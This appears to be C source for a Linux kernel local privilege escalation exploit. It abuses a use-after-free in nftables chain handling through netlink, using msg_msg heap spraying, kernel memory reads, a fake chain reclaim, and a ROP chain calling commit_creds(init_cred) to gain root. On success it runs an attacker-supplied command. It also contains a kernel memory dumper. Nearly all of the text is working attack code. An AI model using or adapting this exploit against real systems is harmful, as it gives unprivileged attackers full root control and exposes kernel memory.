#define O_TBL_UDATA 264

static char g_win_stack[1 << 17] __attribute__((aligned(16)));
static const char *g_expect;
static int g_vok;
static volatile unsigned long g_win_seen;

static void put64(void *p, uint64_t v) { memcpy(p, &v, 8); }
static void put32(void *p, uint32_t v) { memcpy(p, &v, 4); }
static uint64_t rd64(uint64_t a) { uint64_t v = 0; if (kread_buf(a, &v, 8, 0) != 8) return 0; return v; }
/* only chase pointers that can plausibly be mapped kernel memory */
static int kaddr_ok(uint64_t a) {
    if (a < 0xffff800000000000ULL) return 0;
    if (a & 7) return 0;
    if (a >= 0xffffffff00000000ULL) return 0;   /* text/data: avoid, keep to heap/vmalloc */
    return 1;
}

static void win(void) {
    g_win_seen = 1;
    dprintf(1, "[+] back in userspace: uid=%d euid=%d\n", getuid(), geteuid());
    if (getuid() != 0) { dprintf(1, "[-] not root\n"); _exit(2); }
    int fd = open("/root/lpe_proof", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd >= 0) { dprintf(fd, "uid=%d euid=%d kernel=%s\n", getuid(), geteuid(), "6.6.95.bck.4-rc6"); close(fd); }
    dprintf(1, "[+] /root/lpe_proof written, uid=0 in init userns\n");
    system("id; grep -E '^(Uid|CapEff|CapBnd|NoNewPrivs)' /proc/self/status");
    const char *cmd = getenv("CMD");
    if (cmd) { dprintf(1, "[*] CMD: %s\n", cmd); system(cmd); }
    _exit(0);
}

/* fake blob: 192 bytes, one rule with 6 immediate exprs writing the ROP chain */
static void build_blob(unsigned char *fbu, uint64_t win_addr, uint64_t user_rsp) {
    uint64_t rop[12] = {
        ADDR_POP_RDI, ADDR_INIT_CRED, ADDR_COMMIT_CREDS, ADDR_KPTI_TRAMP,
        0, 0, win_addr, 0x33, 0x202, user_rsp, 0x2b, 0
    };
    memset(fbu, 0, 256);
    put64(fbu + 0x00, 0x100);                 /* blob->size */
    put64(fbu + 0x08, (uint64_t)((6 * 0x20) << 1)); /* rule: is_last=0 dlen=0xc0 */
    for (int i = 0; i < 6; i++) {
        unsigned char *e = fbu + 0x10 + i * 0x20;
        put64(e + 0x00, ADDR_NFT_IMM_OPS);
        put64(e + 0x08, rop[2 * i]);
        put64(e + 0x10, rop[2 * i + 1]);
        e[0x18] = (unsigned char)(66 + 4 * i);   /* dreg */
        e[0x19] = 16;                            /* dlen */
    }
    put64(fbu + 0x10 + 6 * 0x20, 1);          /* terminal rule: is_last=1 */
}

static void build_chain(unsigned char *ch, uint64_t blob) {
    memset(ch, 0, 120);
    put64(ch + 0x00, blob);   /* blob_gen_0 */
    put64(ch + 0x08, blob);   /* blob_gen_1 */
    put64(ch + 0x58, ADDR_MARKER_STR); /* name, for reclaim verification */
}

static void lpe_verify_cb(uint64_t h, const uint8_t *name, int nlen, void *arg) {
    (void)h; (void)arg;
    if (getenv("DBG")) {
        printf("[dbg] verdict name nlen=%d bytes=", nlen);
        for (int i = 0; i < nlen && i < 24; i++) printf("%02x", name[i]);
        printf(" |%.*s|\n", nlen > 24 ? 24 : nlen, (const char *)name);
    }
    if (!g_expect || nlen <= 0) return;
    int l = (int)strlen(g_expect) + 1;
    if (nlen >= l && memcmp(name, g_expect, l) == 0) g_vok = 1;
}

static void lo_up(void) {
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) return;
    struct ifreq ifr; memset(&ifr, 0, sizeof(ifr));
    strcpy(ifr.ifr_name, "lo");
    if (ioctl(s, SIOCGIFFLAGS, &ifr) == 0) {
        ifr.ifr_flags |= IFF_UP | IFF_RUNNING;
        ioctl(s, SIOCSIFFLAGS, &ifr);
    }
    close(s);
}

static void send_probe_packet(void) {
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in sa; memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET; sa.sin_port = htons(9);
    sa.sin_addr.s_addr = htonl(0x7f000001);
    sendto(s, "x", 1, 0, (struct sockaddr *)&sa, sizeof(sa));
    close(s);
}

int main(void) {
    if (getenv("KBASE"))
        g_slide = strtoull(getenv("KBASE"), NULL, 0) - 0xffffffff81000000ULL;
    setbuf(stdout, NULL); setbuf(stderr, NULL);
    select_markers();
    int K = getenv("NSTREAM") ? atoi(getenv("NSTREAM")) : 1;
    if (K < 1 || K > 64) errx(1, "bad NSTREAM");
    uint64_t kbase = getenv("KBASE") ? strtoull(getenv("KBASE"), NULL, 0) : 0xffffffff81000000ULL;
    const char *ksyms_file = getenv("KALLSYMS_FILE");
    const char *ranges = getenv("RANGES");
    const char *sections = getenv("SECTIONS");
    int outhex = getenv("OUTHEX") ? atoi(getenv("OUTHEX")) : 0;
    int apic_probe_n = getenv("APIC_PROBE") ? atoi(getenv("APIC_PROBE")) : 1024;
    const char *spec = NULL;

    cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(0, &cs);
    sched_setaffinity(0, sizeof(cs), &cs);
    prctl(PR_SET_NAME, "nftfast", 0, 0, 0);

    if (ranges) {
        parse_ranges(ranges);
    } else if (sections) {
        const char *kpath = ksyms_file ? ksyms_file : "/proc/kallsyms";
        if (load_kallsyms(kpath) != 0)
            errx(1, "cannot load kallsyms file %s", kpath);
        {
            uint64_t t = symval("_text"); if (!t) t = symval("_stext");
            printf("[*] kallsyms: %d symbols, _text=%016llx%s\n", g_nsym,
                   (unsigned long long)t, t ? "" : " (HIDDEN)");
            if (t && !getenv("KBASE")) kbase = t;
            if (!t && !ksyms_file)
                fprintf(stderr, "[!] kallsyms addresses hidden; auto sections may be incomplete, use RANGES\n");
        }
        spec = (sections && strcmp(sections, "default")) ? sections : "text,rodata,data";
        build_pre_sections(spec);
    } else {
        uint64_t dump_base = getenv("DUMP_BASE") ? strtoull(getenv("DUMP_BASE"), NULL, 0) : 0xffffffff81000000ULL;
        uint64_t dump_len = getenv("DUMP_LEN") ? strtoull(getenv("DUMP_LEN"), NULL, 0) : 4096;
        add_seg("dump", dump_base, dump_len, SEG_READ, 0);
    }
    int need_discovery = spec ? spec_needs_discovery(spec) : 0;
    if (!need_discovery && !g_nseg) errx(1, "no segments to dump");
    printf("[*] kdump K=%d kbase=%016llx segments=%d\n", K, (unsigned long long)kbase, g_nseg);
    if (!need_discovery) {
        for (int i = 0; i < g_nseg; i++)
            printf("    seg %02d %-20s %016llx len=%llu kind=%d\n", i, g_seg[i].name,
                   (unsigned long long)g_seg[i].addr, (unsigned long long)g_seg[i].len, g_seg[i].kind);
    }

    g_K = K; g_ns = K;
    if (spec && (spec_has_token(spec, "modules") || spec_has_token(spec, "all")))
        pre_discover_modules();
    preopen_outputs(spec);
    setup_ns();
    int nf = socket(AF_NETLINK, SOCK_RAW, NETLINK_NETFILTER);
    if (nf < 0) err(1, "socket");
    int rcvbuf = 4 << 20;
    setsockopt(nf, SOL_SOCKET, SO_RCVBUF, &rcvbuf, sizeof(rcvbuf));
    struct sockaddr_nl sa = { .nl_family = AF_NETLINK };
    if (bind(nf, (struct sockaddr*)&sa, sizeof(sa)) < 0) err(1, "bind");
    struct timeval tv = { .tv_sec = 2 }; setsockopt(nf, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    g_nf = nf; g_seq = 0;

    g_tnames = calloc(K, sizeof(char*));
    g_handles = calloc(K, sizeof(uint64_t));
    for (int i = 0; i < K; i++) {
        g_tnames[i] = malloc(64);
        snprintf(g_tnames[i], 64, "V%030d", i);
    }
    int qid = msgget(IPC_PRIVATE, IPC_CREAT | 0600);
    if (qid < 0) err(1, "msgget");
    g_qid = qid;

    struct nlbuf b; nlbuf_init(&b, 1 << 20);
    struct nlmsghdr *nlh;
    batch_begin(&b, &g_seq);
    nlh = nft_begin(&b, NFT_MSG_NEWTABLE, NLM_F_CREATE, g_family, &g_seq);
    nla_add_str(nlh, NFTA_TABLE_NAME, TABLE); nft_end(&b, nlh);
    nlh = nft_begin(&b, NFT_MSG_NEWCHAIN, NLM_F_CREATE, g_family, &g_seq);
    nla_add_str(nlh, NFTA_CHAIN_TABLE, TABLE);
    nla_add_str(nlh, NFTA_CHAIN_NAME, BCHAIN);
    { int hk = nla_nest_start(nlh, NFTA_CHAIN_HOOK);
      nla_add_u32(nlh, NFTA_HOOK_HOOKNUM, NF_INET_LOCAL_OUT);
      nla_add_u32(nlh, NFTA_HOOK_PRIORITY, 0); nla_nest_end(nlh, hk); }
    nla_add_str(nlh, NFTA_CHAIN_TYPE, "filter");
    nla_add_u32(nlh, NFTA_CHAIN_POLICY, NF_ACCEPT);
    nft_end(&b, nlh);
    for (int i = 0; i < K; i++) {
        char mn[32]; snprintf(mn, sizeof(mn), "m%03d", i);
        nlh = nft_begin(&b, NFT_MSG_NEWSET, NLM_F_CREATE, g_family, &g_seq);
        nla_add_str(nlh, NFTA_SET_TABLE, TABLE);
        nla_add_str(nlh, NFTA_SET_NAME, mn);
        nla_add_u32(nlh, NFTA_SET_KEY_TYPE, 13);
        nla_add_u32(nlh, NFTA_SET_KEY_LEN, 4);
        nla_add_u32(nlh, NFTA_SET_FLAGS, NFT_SET_MAP);
        nla_add_u32(nlh, NFTA_SET_DATA_TYPE, 0xffffff00U);
        nla_add_u32(nlh, NFTA_SET_DATA_LEN, 4);
        nla_add_u32(nlh, NFTA_SET_ID, 7 + i);
        nft_end(&b, nlh);
    }
    for (int i = 0; i < K; i++) {
        nlh = nft_begin(&b, NFT_MSG_NEWCHAIN, NLM_F_CREATE, g_family, &g_seq);
        nla_add_str(nlh, NFTA_CHAIN_TABLE, TABLE);
        nla_add_str(nlh, NFTA_CHAIN_NAME, g_tnames[i]); nft_end(&b, nlh);
    }
    {
        unsigned char fbu[256];
        uint64_t ursp = (uint64_t)(uintptr_t)(g_win_stack + sizeof(g_win_stack) - 0x200) - 8; /* ABI: rsp%16==8 at entry */
        build_blob(fbu, (uint64_t)(uintptr_t)&win, ursp);
        nlh = nft_begin(&b, NFT_MSG_NEWTABLE, NLM_F_CREATE, g_family, &g_seq);
        nla_add_str(nlh, NFTA_TABLE_NAME, "fb");
        nla_add(nlh, NFTA_TABLE_USERDATA, fbu, sizeof(fbu));
        nft_end(&b, nlh);
    }
    batch_end(&b, &g_seq);
    nl_send(nf, &b);
    { int rc = nl_drain(nf); if (rc) errx(1, "phase1 rc=%d", rc); }
    usleep(10000);

    b.len = 0; batch_begin(&b, &g_seq);
    for (int i = 0; i < K; i++) {
        char mn[32]; snprintf(mn, sizeof(mn), "m%03d", i);
        nlh = nft_begin(&b, NFT_MSG_NEWSETELEM, NLM_F_CREATE, g_family, &g_seq);
        nla_add_str(nlh, NFTA_SET_ELEM_LIST_TABLE, TABLE);
        nla_add_str(nlh, NFTA_SET_ELEM_LIST_SET, mn);
        { int elems = nla_nest_start(nlh, NFTA_SET_ELEM_LIST_ELEMENTS);
          int elem  = nla_nest_start(nlh, NFTA_LIST_ELEM);
          nla_add_u32(nlh, NFTA_SET_ELEM_FLAGS, NFT_SET_ELEM_CATCHALL);
          { int data = nla_nest_start(nlh, NFTA_SET_ELEM_DATA);
            int verd = nla_nest_start(nlh, NFTA_DATA_VERDICT);
            nla_add_u32(nlh, 1, (uint32_t)NFT_GOTO);
            nla_add_str(nlh, 2, g_tnames[i]);
            nla_nest_end(nlh, verd); nla_nest_end(nlh, data); }
          nla_nest_end(nlh, elem); nla_nest_end(nlh, elems); }
        nft_end(&b, nlh);
    }
    batch_end(&b, &g_seq);
    nl_send(nf, &b);
    { int rc = nl_drain(nf); if (rc) errx(1, "phase2 rc=%d", rc); }
    usleep(10000);

    b.len = 0; batch_begin(&b, &g_seq);
    for (int i = 0; i < K; i++) {
        nlh = nft_begin(&b, NFT_MSG_NEWRULE, NLM_F_APPEND|NLM_F_CREATE, g_family, &g_seq);
        nla_add_str(nlh, NFTA_RULE_TABLE, TABLE);
        nla_add_str(nlh, NFTA_RULE_CHAIN, BCHAIN);
        { int exprs = nla_nest_start(nlh, NFTA_RULE_EXPRESSIONS);
          int expr  = nla_nest_start(nlh, NFTA_LIST_ELEM);
          nla_add_str(nlh, NFTA_EXPR_NAME, "immediate");
          { int d  = nla_nest_start(nlh, NFTA_EXPR_DATA);
            nla_add_u32(nlh, 1, 0);
            { int dd = nla_nest_start(nlh, 2);
              int v  = nla_nest_start(nlh, 2);
              nla_add_u32(nlh, 1, (uint32_t)NFT_GOTO);
              nla_add_str(nlh, 2, g_tnames[i]);
              nla_nest_end(nlh, v); nla_nest_end(nlh, dd); }
            nla_nest_end(nlh, d); }
          nla_nest_end(nlh, expr); nla_nest_end(nlh, exprs); }
        nft_end(&b, nlh);
    }
    batch_end(&b, &g_seq);
    nl_send(nf, &b);
    { int rc = nl_drain(nf); if (rc) errx(1, "phase3 rc=%d", rc); }
    usleep(10000);

    int rc = getrule_dump(nf, &g_seq, pre_cb, NULL);
    int nh = 0; for (int i = 0; i < K; i++) if (g_handles[i]) nh++;
    printf("[+] setup: rules=%d handles=%d/%d\n", rc, nh, K);
    if (nh != K) errx(1, "missing rule handles");

    /* Trigger */
    b.len = 0; batch_begin(&b, &g_seq);
    for (int i = 0; i < K; i++) {
        char mn[32]; snprintf(mn, sizeof(mn), "m%03d", i);
        nlh = nft_begin(&b, NFT_MSG_DELSET, 0, g_family, &g_seq);
        nla_add_str(nlh, NFTA_SET_TABLE, TABLE);
        nla_add_str(nlh, NFTA_SET_NAME, mn); nft_end(&b, nlh);
    }
    nlh = nft_begin(&b, NFT_MSG_NEWRULE, NLM_F_APPEND|NLM_F_CREATE, g_family, &g_seq);
    nla_add_str(nlh, NFTA_RULE_TABLE, TABLE);
    nla_add_str(nlh, NFTA_RULE_CHAIN, "__bogus__"); nft_end(&b, nlh);
    batch_end(&b, &g_seq);
    nl_send(nf, &b); nl_drain(nf);

    b.len = 0; batch_begin(&b, &g_seq);
    nlh = nft_begin(&b, NFT_MSG_NEWCHAIN, NLM_F_CREATE, g_family, &g_seq);
    nla_add_str(nlh, NFTA_CHAIN_TABLE, TABLE);
    nla_add_str(nlh, NFTA_CHAIN_NAME, "gcflip"); nft_end(&b, nlh);
    batch_end(&b, &g_seq);
    nl_send(nf, &b); nl_drain(nf);

    b.len = 0; batch_begin(&b, &g_seq);
    for (int i = 0; i < K; i++) {
        char mn[32]; snprintf(mn, sizeof(mn), "m%03d", i);
        nlh = nft_begin(&b, NFT_MSG_DELSET, 0, g_family, &g_seq);
        nla_add_str(nlh, NFTA_SET_TABLE, TABLE);
        nla_add_str(nlh, NFTA_SET_NAME, mn); nft_end(&b, nlh);
    }
    batch_end(&b, &g_seq);
    nl_send(nf, &b);
    rc = nl_drain(nf); if (rc) errx(1, "clean DELSET rc=%d", rc);

    b.len = 0; batch_begin(&b, &g_seq);
    for (int i = 0; i < K; i++) {
        nlh = nft_begin(&b, NFT_MSG_DELCHAIN, 0, g_family, &g_seq);
        nla_add_str(nlh, NFTA_CHAIN_TABLE, TABLE);
        nla_add_str(nlh, NFTA_CHAIN_NAME, g_tnames[i]); nft_end(&b, nlh);
    }
    batch_end(&b, &g_seq);
    nl_send(nf, &b);
    rc = nl_drain(nf); if (rc) errx(1, "DELCHAIN rc=%d", rc);
    printf("[+] chains freed\n");
    usleep(300000);

    int *stream_mid = calloc(K, sizeof(int));
    struct msgbuf80 m;
    int *working = calloc(K, sizeof(int));
    int nworking = 0;
    const char *allupd = getenv("ALLUPD");
    if (allupd) {
        uint64_t pb = strtoull(allupd, NULL, 0);
        int sent = 0;
        for (int id = 0; id < MAX_SPRAY; id++) {
            msg_make_ptr(&m, id + 1, pb);
            if (msgsnd(qid, &m, MSG_TEXT_SZ, IPC_NOWAIT) == 0) sent++;
        }
        printf("[*] allupd: %d/%d msgs point at %016llx\n", sent, MAX_SPRAY,
               (unsigned long long)pb);
        stream_mid[0] = 1; working[0] = 1; nworking = 1;
        g_working = working; g_stream_mid = stream_mid; g_nworking = 1;
        g_safe_marker = pb;
    } else {
        int *stream_mid = calloc(K, sizeof(int));
        struct msgbuf80 m;
        int sprayed = 0, mapped = 0;
        uint64_t t_spray = now_us();
        int last_mapped = 0;
        while (sprayed < MAX_SPRAY && mapped < K) {
            int id = sprayed;
            uint64_t mptr = kbase + g_markers[id].off;
            msg_make_ptr(&m, id + 1, mptr);
            if (msgsnd(qid, &m, MSG_TEXT_SZ, 0) < 0) err(1, "msgsnd spray %d", id);
            sprayed++;
            struct map_ctx mc = { .smid = stream_mid, .sprayed = sprayed };
            getrule_dump(nf, &g_seq, map_cb, &mc);
            mapped = 0; for (int i = 0; i < K; i++) if (stream_mid[i]) mapped++;
            if (mapped != last_mapped) {
                printf("[*] spray=%d mapped=%d/%d\n", sprayed, mapped, K);
                last_mapped = mapped;
            }
            if ((sprayed & 7) == 0 && mapped < K) usleep(10000);
        }
        if (mapped < K) errx(1, "could not map all streams (%d/%d)", mapped, K);
        printf("[*] dispatch ready in %.1f ms\n", (now_us() - t_spray) / 1000.0);

        int *working = calloc(K, sizeof(int));
        int nworking = 0;
        for (int i = 0; i < K; i++) {
            int base = 500 + i * 8;
            int ok = 0;
            for (int t = 0; t < 8 && base + t < g_nmarkers; t++) {
                int vid = base + t;
                uint64_t vptr = kbase + g_markers[vid].off;
                msg_update(qid, stream_mid[i], vptr);
                struct verify_ctx vc = { .handle = g_handles[i],
                                         .s = g_markers[vid].s,
                                         .l = (int)strlen(g_markers[vid].s) + 1,
                                         .ok = 0 };
                getrule_dump(nf, &g_seq, verify_cb, &vc);
                if (vc.ok) { ok = 1; break; }
            }
            if (ok) {
                working[i] = 1; nworking++;
            } else {
                struct msgbuf80 r;
                if (msgrcv(qid, &r, MSG_TEXT_SZ, stream_mid[i], 0) < 0)
                    err(1, "msgrcv cleanup");
                stream_mid[i] = 0;
            }
        }
        printf("[+] verified %d/%d streams updatable\n", nworking, K);
        if (!nworking) errx(1, "no updatable streams in current slab");

        g_working = working; g_stream_mid = stream_mid; g_nworking = nworking;
        g_safe_marker = kbase + g_markers[0].off;
    }

    if (getenv("MODE") && !strcmp(getenv("MODE"), "lpe")) {
        /* ---- sanity: fixed addresses must match this boot ---- */
        uint64_t ev = rd64(ADDR_NFT_IMM_OPS);
        unsigned char gb[2] = {0, 0};
        kread_buf(ADDR_POP_RDI, gb, 2, 0);
        printf("[*] check: nft_immediate_ops[0]=%016llx gadget=%02x%02x\n",
               (unsigned long long)ev, gb[0], gb[1]);
        if (ev != 0xffffffff81aa0bd0ULL + g_slide || gb[0] != 0x5f || gb[1] != 0xc3)
            errx(1, "address layout mismatch (slide?) - abort");
        if (getenv("STAGE") && !strcmp(getenv("STAGE"), "probe")) {
            printf("[+] PROBE_OK base=%016llx\n",
                   (unsigned long long)(0xffffffff81000000ULL + g_slide));
            exit(0);
        }

        /* ---- 1. walk to our task -> netns -> nftables_pernet -> table "fb" ---- */
        uint64_t t = ADDR_INIT_TASK, me = 0;
        for (int i = 0; i < 4000; i++) {
            char cm[17]; memset(cm, 0, sizeof(cm));
            kread_buf(t + O_COMM, cm, 16, 0);
            if (!memcmp(cm, "nftfast", 7)) { me = t; break; }
            uint64_t nx = rd64(t + O_TASKS);
            if (!kaddr_ok(nx)) break;
            t = nx - O_TASKS;
            if (!kaddr_ok(t)) break;
        }
        if (!me) errx(1, "task_struct not found");
        uint64_t ns = rd64(me + O_NSPROXY);
        uint64_t net = kaddr_ok(ns) ? rd64(ns + O_NS_NET) : 0;
        uint64_t gen = kaddr_ok(net) ? rd64(net + O_NET_GEN) : 0;
        if (!kaddr_ok(gen)) errx(1, "net_generic pointer looks invalid");
        uint32_t glen = 0;
        if (gen) kread_buf(gen, &glen, 4, 0);
        printf("[*] task=%016llx net=%016llx gen=%016llx len=%u\n",
               (unsigned long long)me, (unsigned long long)net,
               (unsigned long long)gen, glen);
        if (!gen || glen == 0 || glen > 512) errx(1, "bad net_generic");
        uint64_t U = 0;
        for (uint32_t i = 0; i < glen && !U; i++) {
            uint64_t pn = rd64(gen + 24 + 8 * (uint64_t)i);
            if (!kaddr_ok(pn)) continue;
            uint64_t nxt = rd64(pn), prv = rd64(pn + 8);
            if (!kaddr_ok(nxt) || !kaddr_ok(prv)) continue;   /* not a list_head */
            uint64_t cur = nxt;
            for (int j = 0; j < 16 && cur != pn; j++) {
                if (!kaddr_ok(cur)) break;
                uint64_t namep = rd64(cur + O_TBL_NAME);
                if (kaddr_ok(namep)) {
                    char nm[17]; memset(nm, 0, sizeof(nm));
                    kread_cstr(namep, nm, 16);
                    if (!strcmp(nm, "fb")) { U = rd64(cur + O_TBL_UDATA); break; }
                }
                uint64_t nx2 = rd64(cur);
                if (nx2 != pn && !kaddr_ok(nx2)) break;
                cur = nx2;
            }
        }
        if (!U || !kaddr_ok(U)) errx(1, "blob table not found (U=%016llx)", (unsigned long long)U);
        printf("[+] blob buffer U = %016llx\n", (unsigned long long)U);
        printf("[*] blob head: size=%016llx rule=%016llx expr0_ops=%016llx dreg=%02x dlen=%02x\n",
               (unsigned long long)rd64(U), (unsigned long long)rd64(U + 8),
               (unsigned long long)rd64(U + 0x10), (unsigned)rd64(U + 0x28), (unsigned)rd64(U + 0x29) >> 32);
        if (getenv("STAGE") && !strcmp(getenv("STAGE"), "walk")) exit(0);

        /* ---- 2. release the msg_msg occupying the dangling chain ---- */
        int s0 = -1;
        for (int i = 0; i < g_K; i++) if (g_working[i]) { s0 = i; break; }
        if (s0 < 0) errx(1, "no working stream");
        struct msgbuf80 rr;
        if (msgrcv(qid, &rr, MSG_TEXT_SZ, stream_mid[s0], 0) < 0)
            err(1, "msgrcv release");
        g_working[s0] = 0;
        printf("[*] slot released, spraying fake chain (kmalloc-128)\n");

        /* ---- 3. reclaim the same slot with table userdata (full control) ---- */
        unsigned char ch[120];
        build_chain(ch, U);
        struct nlbuf sb; nlbuf_init(&sb, 1 << 20);
        batch_begin(&sb, &g_seq);
        for (int i = 0; i < 64; i++) {
            char nm[32]; snprintf(nm, sizeof(nm), "P%03d", i);
            nlh = nft_begin(&sb, NFT_MSG_NEWTABLE, NLM_F_CREATE, g_family, &g_seq);
            nla_add_str(nlh, NFTA_TABLE_NAME, nm);
            nla_add(nlh, NFTA_TABLE_USERDATA, ch, sizeof(ch));
            nft_end(&sb, nlh);
        }
        batch_end(&sb, &g_seq);
        nl_send(nf, &sb);
        { int src = nl_drain(nf); printf("[*] spray tables rc=%d\n", src); }

        /* ---- 4. verify: verdict chain name must read back our marker ---- */
        g_expect = "initcall_blacklist"; g_vok = 0;
        getrule_dump(nf, &g_seq, lpe_verify_cb, NULL);
        if (!g_vok) errx(1, "fake chain did not land on the freed slot");
        printf("[+] fake chain confirmed at the dangling pointer\n");

        /* ---- 5. fire ---- */
        lo_up();
        printf("[*] firing packet: nft_do_chain -> immediate dreg=66 -> ret -> ROP\n");
        send_probe_packet();
        printf("[-] trigger returned, uid=%d (hijack did not fire)\n", getuid());
        exit(3);
    }
    if (need_discovery) {
        if (spec && spec_needs_bounds(spec) && discover_bounds() != 0)
            errx(1, "boundary discovery failed");
        build_auto_sections(spec);
        if (!g_nseg) errx(1, "no segments to dump");
        printf("[*] final segments=%d\n", g_nseg);
        for (int i = 0; i < g_nseg; i++)
            printf("    seg %02d %-20s %016llx len=%llu kind=%d\n", i, g_seg[i].name,
                   (unsigned long long)g_seg[i].addr, (unsigned long long)g_seg[i].len, g_seg[i].kind);
    }
    uint64_t t0 = now_us();

    for (int i = 0; i < g_nseg; i++) {
        struct seg *sg = &g_seg[i];
        if (sg->kind == SEG_READ) dump_seg_read(sg);
        else if (sg->kind == SEG_FILL) {
            sg->buf = malloc(sg->len);
            if (!sg->buf) err(1, "malloc fill");
            memset(sg->buf, sg->fill, sg->len);
        } else if (sg->kind == SEG_SCT) dump_sct_seg(sg);
        else if (sg->kind == SEG_APIC) probe_apic(sg, apic_probe_n);
        else if (sg->kind == SEG_PTR16) {
            sg->buf = calloc(1, sg->len);
            if (!sg->buf) err(1, "calloc ptr16");
            uint64_t v = sg->addr;
            for (uint64_t o = 0; o + 8 <= sg->len; o += 8) memcpy(sg->buf + o, &v, 8);
        }
    }
    uint64_t dt = now_us() - t0;
    uint64_t total = 0, total_missing = 0;
    for (int i = 0; i < g_nseg; i++) { total += g_seg[i].len; total_missing += g_seg[i].missing; }
    printf("[+] DUMP DONE time_ms=%.1f total=%llu missing=%llu segments=%d rate=%.1f KB/s\n",
           dt / 1000.0, (unsigned long long)total, (unsigned long long)total_missing, g_nseg,
           (double)total * 1000000.0 / (double)(dt ? dt : 1) / 1024.0);

    const char *outfile = getenv("OUTFILE");
    const char *outdir = getenv("OUTDIR");
    if (outfile) {
        if (g_outfile_fd < 0)
            fprintf(stderr, "[!] OUTFILE %s was not preopened\n", outfile);
        else {
            int ok = 1;
            for (int i = 0; i < g_nseg && ok; i++) {
                if (write_fd_all(g_outfile_fd, g_seg[i].buf, g_seg[i].len) < 0) {
                    fprintf(stderr, "[!] write OUTFILE %s: %s\n", outfile, strerror(errno));
                    ok = 0;
                }
            }
            close(g_outfile_fd);
            if (ok) printf("[+] wrote %s\n", outfile);
        }
    }
    if (outdir) {
        for (int i = 0; i < g_nseg; i++) {
            int fd = out_fd_for_name(g_seg[i].name);
            if (fd < 0) {
                fprintf(stderr, "[!] no preopened fd for %s.bin\n", g_seg[i].name);
                continue;
            }
            if (write_fd_all(fd, g_seg[i].buf, g_seg[i].len) == 0) {
                printf("[+] wrote %s/%s.bin len=%llu\n", outdir, g_seg[i].name,
                       (unsigned long long)g_seg[i].len);
            } else {
                fprintf(stderr, "[!] write %s/%s.bin: %s\n", outdir, g_seg[i].name, strerror(errno));
            }
            close(fd);
        }
        if (g_manifest_fd >= 0) {
            for (int i = 0; i < g_nseg; i++) {
                char line[512];
                int n = snprintf(line, sizeof(line),
                                 "%s %016llx %llu missing=%llu file=%s.bin\n",
                                 g_seg[i].name, (unsigned long long)g_seg[i].addr,
                                 (unsigned long long)g_seg[i].len,
                                 (unsigned long long)g_seg[i].missing, g_seg[i].name);
                if (n > 0) write_fd_all(g_manifest_fd, (const uint8_t*)line, (size_t)n);
            }
            close(g_manifest_fd);
        }
        cleanup_unused_candidates(outdir);
    }
    if (outhex) {
        for (int i = 0; i < g_nseg; i++) {
            struct seg *sg = &g_seg[i];
            for (uint64_t o = 0; o < sg->len; o += 16) {
                printf("%016llx: ", (unsigned long long)(sg->addr + o));
                for (uint64_t j = 0; j < 16 && o + j < sg->len; j++) printf("%02x", sg->buf[o + j]);
                printf("\n");
            }
        }
    }
    printf("== KDUMP EXIT ==\n");
    return 0;
}
